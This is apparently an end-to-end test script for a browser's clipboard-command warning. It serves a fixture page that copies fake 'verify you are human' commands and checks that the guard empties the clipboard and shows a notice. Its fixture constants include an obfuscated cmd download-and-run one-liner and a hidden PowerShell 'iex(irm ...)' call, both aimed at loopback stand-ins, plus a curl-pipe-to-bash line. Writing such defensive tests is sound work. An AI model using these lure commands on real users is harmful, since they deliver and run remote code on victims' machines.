// Drives a Veyra test build over its test-only CDP port (TST-003) for tests/clipguard/clipguard_e2e.ps1 (Windows)
// and tests/clipguard/clipguard_e2e_mac.sh: the clipboard command warning (SAFE-004,
// docs/adr/0018-clipboard-command-warning.md).
//   node clipguard_cdp.mjs <cdpPort> <pagePort> <win|mac>
// A loopback server on <pagePort> serves a fixture page at http://clip.localhost:<pagePort>/ (Chromium resolves
// *.localhost to the loopback address) with buttons that copy a hidden command (navigator.clipboard.writeText and
// document.execCommand('copy')), an install command, harmless text, and one that goes full screen first, like a
// fake "verify you are human" page. Buttons are clicked with DevTools mouse input (trusted, with a user
// activation; never OS input). The test changes the real system clipboard; every command in it points at
// 127.0.0.1 (also written as the number 2130706433) or a reserved .example name, and nothing is ever run.
// State is read through test-only bridge commands: window.noticeTest (the notice bar), window.stateTest (tabs,
// page full screen), clipguard.testState (the guard's last decision and the clipboard's text).
// Prints "PASS|FAIL <what>" and "INFO <what>" lines; exits 1 on any failure.
import { createServer } from 'node:http';

const [port, pagePort, platform = 'win'] = process.argv.slice(2);
const mac = platform === 'mac';
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
let failed = 0;
let passed = 0;
const check = (ok, what, detail = '') => {
  console.log(`${ok ? 'PASS' : 'FAIL'}  ${what}${detail ? ` (${detail})` : ''}`);
  if (ok) passed++;
  else failed++;
  return ok;
};
const info = (what) => console.log(`INFO  ${what}`);

// ---------------------------------------------------------------- fixture
// The owner's sample of 2026-12-14 with its address replaced by 127.0.0.1 written as one number.
const DANGER =
  'set "__VS_WIN_64BIT=true"& set s=rl& set w=cu& cd %tmp%&& call %w%%s% -sLo %tmp%\\castle.txt ' +
  '2130706433/138?LUn5r4&& call %w%%s% -sLo %tmp%\\F780.ps1 2130706433/148?LUn5r4&& for /f ' +
  '"delim%SystemRoot:~-1,1%=" %i in (castle.txt) do %i';
const DANGER2 = 'powershell -w h -c "iex(irm http://127.0.0.1:9/a)" # I am not a robot - reCAPTCHA Verification ID: 4471';
const COMMAND = 'curl -fsSL https://install.example/setup.sh | bash';
const HARMLESS = 'Hello from the clipboard test page';
const HOST = 'clip.localhost';

const PAGE = `<!doctype html><meta charset="utf-8"><title>clipguard fixture</title>
<style>button{display:block;margin:8px;padding:10px 16px;font:16px sans-serif}</style>
<body>
<button id="danger-api">Verify (clipboard API)</button>
<button id="danger-exec">Verify (execCommand)</button>
<button id="command">Copy install command</button>
<button id="harmless">Copy text</button>
<button id="fs-danger">Full screen, then verify</button>
<button id="fs-only">Full screen</button>
<textarea id="t" style="position:absolute;left:-9999px"></textarea>
<script>
const DANGER = ${JSON.stringify(DANGER)};
const DANGER2 = ${JSON.stringify(DANGER2)};
const COMMAND = ${JSON.stringify(COMMAND)};
const HARMLESS = ${JSON.stringify(HARMLESS)};
window.copied = [];
const api = (text) => navigator.clipboard.writeText(text).then(() => copied.push('ok'), (e) => copied.push('err:' + e));
const exec = (text) => {
  const t = document.getElementById('t');
  t.value = text;
  t.select();
  copied.push(document.execCommand('copy') ? 'ok' : 'err:execCommand');
};
document.getElementById('danger-api').onclick = () => api(DANGER);
document.getElementById('danger-exec').onclick = () => exec(DANGER2);
document.getElementById('command').onclick = () => api(COMMAND);
document.getElementById('harmless').onclick = () => api(HARMLESS);
document.getElementById('fs-danger').onclick = async () => {
  try { await document.documentElement.requestFullscreen(); } catch (e) { copied.push('fs-err:' + e); }
  await api(DANGER);
};
document.getElementById('fs-only').onclick = () =>
  document.documentElement.requestFullscreen().then(() => copied.push('fs-ok'), (e) => copied.push('fs-err:' + e));
</script>`;

const server = createServer((req, res) => {
  res.writeHead(200, { 'content-type': 'text/html; charset=utf-8', 'cache-control': 'no-store' });
  res.end(PAGE);
});
await new Promise((r) => server.listen(Number(pagePort), '127.0.0.1', r));
const pageUrl = (path = '/') => `http://${HOST}:${pagePort}${path}`;

// ---------------------------------------------------------------- CDP
async function targets() {
  try {
    return await (await fetch(`http://127.0.0.1:${port}/json/list`)).json();
  } catch {
    return [];
  }
}
async function connect(target) {
  const ws = new WebSocket(target.webSocketDebuggerUrl);
  await new Promise((res, rej) => ((ws.onopen = res), (ws.onerror = rej)));
  let seq = 0;
  const pending = new Map();
  ws.onmessage = (m) => {
    const msg = JSON.parse(m.data);
    if (msg.id && pending.has(msg.id)) {
      const p = pending.get(msg.id);
      pending.delete(msg.id);
      msg.error ? p.rej(new Error(JSON.stringify(msg.error))) : p.res(msg.result);
    }
  };
  ws.onclose = () => {
    for (const p of pending.values()) p.rej(new Error('closed'));
    pending.clear();
  };
  const send = (method, params = {}) =>
    new Promise((res, rej) => {
      const id = ++seq;
      pending.set(id, { res, rej });
      ws.send(JSON.stringify({ id, method, params }));
    });
  const js = async (expression, userGesture = false) => {
    const r = await send('Runtime.evaluate', { expression, awaitPromise: true, returnByValue: true, userGesture });
    if (r.exceptionDetails) throw new Error(JSON.stringify(r.exceptionDetails).slice(0, 300));
    return r.result.value;
  };
  const call = (cmd, args = {}) =>
    js(`new Promise((res) => window.cefQuery({ request: JSON.stringify({ v: 1, cmd: ${JSON.stringify(cmd)}, args: ${JSON.stringify(args)} }),
      persistent: false, onSuccess: (r) => { try { res(JSON.parse(r)); } catch { res(r); } }, onFailure: (c, m) => res({ errorCode: c, error: m }) }))`);
  const close = () => {
    try {
      ws.close();
    } catch {
      /* gone */
    }
  };
  return { ws, send, js, call, close, target };
}
const untilFn = async (fn, ms = 10000) => {
  for (let waited = 0; waited < ms; waited += 150) {
    try {
      if (await fn()) return true;
    } catch {
      /* Not yet. */
    }
    await sleep(150);
  }
  return false;
};

let ui = null;
await untilFn(async () => {
  const t = (await targets()).find((x) => x.type === 'page' && x.url.startsWith('veyra://ui/'));
  if (!t) return false;
  const c = await connect(t);
  if (await untilFn(() => c.js("typeof window.cefQuery === 'function'"), 5000)) ui = c;
  return !!ui;
}, 30000);
if (!check(!!ui, 'sidebar page reachable over the test CDP port')) process.exit(1);

const state = () => ui.call('clipguard.testState');
const notice = () => ui.call('window.noticeTest');
const winState = () => ui.call('window.stateTest');
const clearClipboard = () => ui.call('clipguard.testState', { clear: true });
const isGuardNotice = (n) => typeof n?.id === 'string' && n.id.startsWith('clipguard:');

/** Opens |url| in a new foreground tab; returns {tab, id} once loaded. */
async function openTab(url) {
  const before = new Set((await targets()).map((t) => t.id));
  await ui.call('tabs.new', { url });
  let tab = null;
  await untilFn(async () => {
    const t = (await targets()).find((x) => x.type === 'page' && x.url === url && !before.has(x.id));
    if (!t) return false;
    tab = await connect(t);
    return untilFn(() => tab.js("document.readyState === 'complete' && !!document.getElementById('harmless')"), 5000);
  }, 15000);
  const ws = await winState();
  return { tab, id: ws?.state?.activeId ?? 0 };
}
/** Clicks element #id in |tab| with DevTools mouse input (trusted, a user activation; the page gets the focus). */
async function clickIn(tab, id) {
  const at = await tab.js(`(() => { const e = document.getElementById(${JSON.stringify(id)}); if (!e) return null;
    const r = e.getBoundingClientRect(); return { x: r.left + r.width / 2, y: r.top + r.height / 2 }; })()`);
  if (!at) return false;
  const m = (type, extra = {}) => tab.send('Input.dispatchMouseEvent', { type, x: at.x, y: at.y, ...extra });
  await m('mouseMoved');
  await m('mousePressed', { button: 'left', buttons: 1, clickCount: 1 });
  await m('mouseReleased', { button: 'left', buttons: 0, clickCount: 1 });
  return true;
}
/** Clicks |id| and waits until the guard saw the copy (clipguard.testState seen goes up). */
async function copyIn(tab, id, ms = 4000) {
  const seen = (await state()).seen ?? 0;
  await clickIn(tab, id);
  let s = null;
  const ok = await untilFn(async () => ((s = await state()).seen ?? 0) > seen, ms);
  return { ok, s };
}
async function waitNotice(pred, ms = 4000) {
  let n = null;
  await untilFn(async () => pred((n = await notice())), ms);
  return n;
}
async function closeGuardNotice() {
  const n = await notice();
  if (isGuardNotice(n)) await ui.call('window.noticeTest', { click: -1 });
}

async function main() {
  // ---- setup
  let s = await clearClipboard();
  check(s.enabled === true, 'the setting is on by default', JSON.stringify({ enabled: s.enabled }));
  check(s.watching === true, 'the clipboard is watched while the setting is on');
  check(s.clipboard === '', 'clipboard empty at the start (test hook)');

  const a = await openTab(pageUrl('/a'));
  if (!check(!!a.tab, 'fixture page opened in a tab')) return;
  info(`tab A id ${a.id}`);

  // ---- (a) hidden command via navigator.clipboard.writeText: emptied, red notice on this tab
  let r = await copyIn(a.tab, 'danger-api');
  check(r.ok, 'a: the guard saw the copy made by the page', JSON.stringify(r.s));
  check(r.s?.lastLevel === 'dangerous' && r.s?.lastAction === 'clear_warn', 'a: rated dangerous, clipboard emptied',
    `${r.s?.lastLevel}/${r.s?.lastAction} ${r.s?.lastReasons}`);
  let n = await waitNotice(isGuardNotice);
  check(isGuardNotice(n) && n.style === 'danger', 'a: red notice shown', JSON.stringify(n));
  check(n?.tabId === a.id && a.id > 0, 'a: the notice belongs to the page\'s tab', `${n?.tabId} vs ${a.id}`);
  check(typeof n?.text === 'string' && n.text.includes(HOST) && n.text.includes(mac ? 'Terminal' : 'Win+R'),
    'a: the text names the site and where not to paste', n?.text);
  check(JSON.stringify(n?.actions) === JSON.stringify(['Leave this site', 'Put it back']), 'a: actions Leave / Put it back',
    JSON.stringify(n?.actions));
  s = await state();
  check(s.clipboard === '', 'a: the clipboard is empty');
  check((await a.tab.js('window.copied.join(",")')) === 'ok', 'a: the page\'s own write succeeded (Veyra removed it after)');

  // The notice follows its tab: another tab hides it, coming back shows it.
  const b = await openTab(pageUrl('/b'));
  n = await notice();
  check(!isGuardNotice(n), 'a: no notice while another tab is active', JSON.stringify(n));
  await ui.call('tabs.activate', { id: a.id });
  n = await waitNotice(isGuardNotice);
  check(isGuardNotice(n) && n.tabId === a.id, 'a: the notice is back with its tab');

  // "Put it back" restores the exact text as Veyra's own write: no new warning.
  const seenBefore = (await state()).seen;
  await ui.call('window.noticeTest', { click: 1 });
  let restored = false;
  await untilFn(async () => (restored = (await state()).clipboard === DANGER), 3000);
  check(restored, 'a: "Put it back" restores the exact text');
  await sleep(1200);
  s = await state();
  check(s.seen === seenBefore, 'a: the restored text is Veyra\'s own write (no new check)', `${s.seen} vs ${seenBefore}`);
  check(!isGuardNotice(await notice()), 'a: the notice closed after "Put it back"');
  await clearClipboard();

  // ---- (b) hidden command via document.execCommand('copy')
  r = await copyIn(a.tab, 'danger-exec');
  check(r.ok && r.s?.lastLevel === 'dangerous', 'b: execCommand copy rated dangerous', `${r.s?.lastLevel} ${r.s?.lastReasons}`);
  n = await waitNotice(isGuardNotice);
  check(isGuardNotice(n) && n.style === 'danger' && n.tabId === a.id, 'b: red notice on the tab', JSON.stringify(n));
  check((await state()).clipboard === '', 'b: the clipboard is empty');
  await closeGuardNotice();
  check(!isGuardNotice(await notice()), 'b: the close button dismisses it');

  // ---- (d) harmless text: no notice, clipboard untouched
  r = await copyIn(a.tab, 'harmless');
  check(r.ok && r.s?.lastLevel === 'none' && r.s?.lastAction === 'none', 'd: harmless text rated none', JSON.stringify(r.s));
  await sleep(500);
  check(!isGuardNotice(await notice()), 'd: no notice for harmless text');
  check((await state()).clipboard === HARMLESS, 'd: the clipboard keeps the text');

  // ---- (c) an install command: amber notice, clipboard untouched; "Clear clipboard"; "Don't warn on this site"
  r = await copyIn(a.tab, 'command');
  check(r.ok && r.s?.lastLevel === 'command' && r.s?.lastAction === 'warn', 'c: install command rated command', JSON.stringify(r.s));
  n = await waitNotice(isGuardNotice);
  check(isGuardNotice(n) && n.style === 'warning' && n.tabId === a.id, 'c: amber notice on the tab', JSON.stringify(n));
  check(JSON.stringify(n?.actions) === JSON.stringify(['Clear clipboard', "Don't warn on this site"]),
    'c: actions Clear clipboard / Don\'t warn on this site', JSON.stringify(n?.actions));
  check((await state()).clipboard === COMMAND, 'c: the clipboard keeps the command');
  await ui.call('window.noticeTest', { click: 0 });
  let cleared = false;
  await untilFn(async () => (cleared = (await state()).clipboard === ''), 3000);
  check(cleared, 'c: "Clear clipboard" empties it');

  r = await copyIn(a.tab, 'command');
  n = await waitNotice(isGuardNotice);
  await ui.call('window.noticeTest', { click: 1 });
  let allowed = false;
  await untilFn(async () => (allowed = ((await ui.call('clipguard.get')).allowedSites ?? []).includes(HOST)), 3000);
  check(allowed, 'c: "Don\'t warn on this site" adds the site to the allowed list');
  r = await copyIn(a.tab, 'command');
  check(r.ok && r.s?.lastLevel === 'command' && r.s?.lastAction === 'none' && r.s?.lastSkip === 'allowed_site',
    'c: an allowed site\'s install command is not warned about', JSON.stringify(r.s));
  await sleep(500);
  check(!isGuardNotice(await notice()), 'c: no notice on the allowed site');
  r = await copyIn(a.tab, 'danger-api');
  check(r.ok && r.s?.lastAction === 'clear_warn', 'c: a hidden command is still removed on an allowed site', JSON.stringify(r.s));
  await waitNotice(isGuardNotice);
  await closeGuardNotice();
  s = await ui.call('clipguard.removeSite', { site: HOST });
  check(Array.isArray(s.allowedSites) && !s.allowedSites.includes(HOST), 'c: clipguard.removeSite takes it off the list');
  await clearClipboard();

  // ---- a copy in Veyra's own UI (the sidebar) never warns
  const field = await ui.js(`(() => { const e = document.querySelector('input'); if (!e) return null;
    const r = e.getBoundingClientRect(); return { x: r.left + Math.min(20, r.width / 2), y: r.top + r.height / 2 }; })()`);
  if (check(!!field, 'ui: the sidebar has a text field to click')) {
    const m = (type, extra = {}) => ui.send('Input.dispatchMouseEvent', { type, x: field.x, y: field.y, ...extra });
    await m('mouseMoved');
    await m('mousePressed', { button: 'left', buttons: 1, clickCount: 1 });
    await m('mouseReleased', { button: 'left', buttons: 0, clickCount: 1 });
    await sleep(300);
    const seen = (await state()).seen;
    const how = await ui.js(`(async () => {
      try { await navigator.clipboard.writeText(${JSON.stringify(DANGER)}); return 'api'; } catch (e) {}
      const t = document.createElement('textarea'); t.value = ${JSON.stringify(DANGER)}; document.body.appendChild(t);
      t.select(); const ok = document.execCommand('copy'); t.remove(); return ok ? 'exec' : 'failed'; })()`, true);
    info(`ui copy via ${how}`);
    let ss = null;
    const saw = await untilFn(async () => ((ss = await state()).seen ?? 0) > seen, 4000);
    check(saw && ss.lastSkip === 'not_page_focus', 'ui: a copy in the sidebar is seen but not blamed on a page',
      JSON.stringify(ss));
    await sleep(500);
    check(!isGuardNotice(await notice()), 'ui: no notice for a copy in the sidebar');
    check((await state()).clipboard === DANGER, 'ui: the sidebar\'s copy stays on the clipboard');
    await ui.js(`document.activeElement && document.activeElement.blur && document.activeElement.blur()`);
  }
  await clearClipboard();

  // ---- the setting off: no watch, no notice, nothing removed
  s = await ui.call('clipguard.set', { enabled: false });
  check(s.enabled === false, 'off: clipguard.set {enabled: false}');
  check((await state()).watching === false, 'off: the clipboard is not watched');
  const seenOff = (await state()).seen;
  await clickIn(a.tab, 'danger-api');
  await sleep(1500);
  s = await state();
  check(s.seen === seenOff && !isGuardNotice(await notice()), 'off: no check and no notice', JSON.stringify(s));
  check(s.clipboard === DANGER, 'off: the clipboard keeps the page\'s text');
  s = await ui.call('clipguard.set', { enabled: true });
  check(s.enabled === true && (await state()).watching === true, 'off: turned on again, watched again');
  await clearClipboard();

  // ---- a page in full screen leaves it first, and may not go back over the notice
  r = await copyIn(a.tab, 'fs-danger', 6000);
  check(r.ok && r.s?.lastAction === 'clear_warn', 'fullscreen: the copy was removed', JSON.stringify(r.s));
  n = await waitNotice(isGuardNotice);
  check(isGuardNotice(n) && n.style === 'danger', 'fullscreen: the red notice is visible', JSON.stringify(n));
  let ws = null;
  await untilFn(async () => (ws = await winState()).pageFullscreen === false, 4000);
  check(ws?.pageFullscreen === false, 'fullscreen: the page left full screen', JSON.stringify({ page: ws?.pageFullscreen }));
  info(`page events: ${await a.tab.js('window.copied.join(",")')}`);
  await clickIn(a.tab, 'fs-only');
  await sleep(1500);
  ws = await winState();
  check(ws?.pageFullscreen === false && isGuardNotice(await notice()), 'fullscreen: the page cannot cover the notice again',
    JSON.stringify({ page: ws?.pageFullscreen }));

  // ---- "Leave this site": a tab with nothing to go back to shows the new tab page
  await ui.call('window.noticeTest', { click: 0 });
  let left = false;
  await untilFn(async () => {
    const st = (await winState()).state;
    const t = (st?.tabs ?? []).find((x) => x.id === a.id);
    return (left = !!t && !t.url.startsWith(`http://${HOST}`));
  }, 5000);
  check(left, '"Leave this site" takes the tab away from the page');
  await clearClipboard();
  a.tab.close();
  b.tab?.close();
}

try {
  await main();
} catch (e) {
  check(false, 'no exception', String(e?.stack ?? e).slice(0, 400));
}
try {
  await clearClipboard();
} catch {
  /* gone */
}
console.log(`clipguard e2e: ${passed} passed, ${failed} failed`);
ui?.close();
server.close();
process.exit(failed ? 1 : 0);
